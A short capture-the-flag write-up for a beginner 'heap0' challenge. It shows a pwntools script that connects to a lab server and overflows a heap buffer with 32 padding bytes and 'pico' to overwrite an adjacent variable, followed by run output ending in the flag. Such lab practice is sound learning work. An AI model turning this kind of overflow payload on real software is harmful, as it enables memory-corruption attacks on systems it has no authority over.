## Heap 0

![image](https://hackmd.io/_uploads/BJYkQI1pfx.png)

```bash
khanh@LAPTOP-4AOS3DM5:~/CTF/picoCTF/heap0$ python exploit.py
[*] '/home/khanh/CTF/picoCTF/heap0/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
    Debuginfo:  Yes
[+] Opening connection to chatelaine.cylabacademy.net on port 34721: Done
[*] Switching to interactive mode

Welcome to heap0!
I put my data on the heap so it should be safe from any tampering.
Since my data isn't on the stack I'll even let you write whatever info you want to the heap, I already took care of using malloc for you.

Heap State:
+-------------+----------------+
[*] Address   ->   Heap Data
+-------------+----------------+
[*]   0x5d2a00c282b0  ->   pico
+-------------+----------------+
[*]   0x5d2a00c282d0  ->   bico
+-------------+----------------+

1. Print Heap:          (print the current state of the heap)
2. Write to buffer:     (write to your own personal block of data on the heap)
3. Print safe_var:      (I'll even let you look at my variable on the heap, I'm confident it can't be modified)
4. Print Flag:          (Try to print the flag, good luck)
5. Exit
```

### Exploit

```exxploit.py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwn import *

exe = context.binary = ELF(args.EXE or './chall')




def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
tbreak main
continue
'''.format(**locals())

# -- Exploit goes here --

# io = start()

io = remote('chatelaine.cylabacademy.net', 34721)

payload1 = b'2'
io.sendline(payload1)

payload2 = b'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaapico'
io.sendline(payload2)

payload3 = b'1'
io.sendline(payload3)

payload4 = b'4'
io.sendline(payload4)

io.interactive()
```

```bash
khanh@LAPTOP-4AOS3DM5:~/CTF/picoCTF/heap0$ python exploit.py
[*] '/home/khanh/CTF/picoCTF/heap0/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
    Debuginfo:  Yes
[+] Opening connection to chatelaine.cylabacademy.net on port 34721: Done
[*] Switching to interactive mode

Welcome to heap0!
I put my data on the heap so it should be safe from any tampering.
Since my data isn't on the stack I'll even let you write whatever info you want to the heap, I already took care of using malloc for you.

Heap State:
+-------------+----------------+
[*] Address   ->   Heap Data
+-------------+----------------+
[*]   0x5d2a00c282b0  ->   pico
+-------------+----------------+
[*]   0x5d2a00c282d0  ->   bico
+-------------+----------------+

1. Print Heap:          (print the current state of the heap)
2. Write to buffer:     (write to your own personal block of data on the heap)
3. Print safe_var:      (I'll even let you look at my variable on the heap, I'm confident it can't be modified)
4. Print Flag:          (Try to print the flag, good luck)
5. Exit

Enter your choice: Data for buffer:
1. Print Heap:          (print the current state of the heap)
2. Write to buffer:     (write to your own personal block of data on the heap)
3. Print safe_var:      (I'll even let you look at my variable on the heap, I'm confident it can't be modified)
4. Print Flag:          (Try to print the flag, good luck)
5. Exit

Enter your choice: Heap State:
+-------------+----------------+
[*] Address   ->   Heap Data
+-------------+----------------+
[*]   0x5d2a00c282b0  ->   aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaapico
+-------------+----------------+
[*]   0x5d2a00c282d0  ->   pico
+-------------+----------------+

1. Print Heap:          (print the current state of the heap)
2. Write to buffer:     (write to your own personal block of data on the heap)
3. Print safe_var:      (I'll even let you look at my variable on the heap, I'm confident it can't be modified)
4. Print Flag:          (Try to print the flag, good luck)
5. Exit

Enter your choice:
YOU WIN
academy{my_first_heap_overflow_045474c7}
[*] Got EOF while reading in interactive
$
```
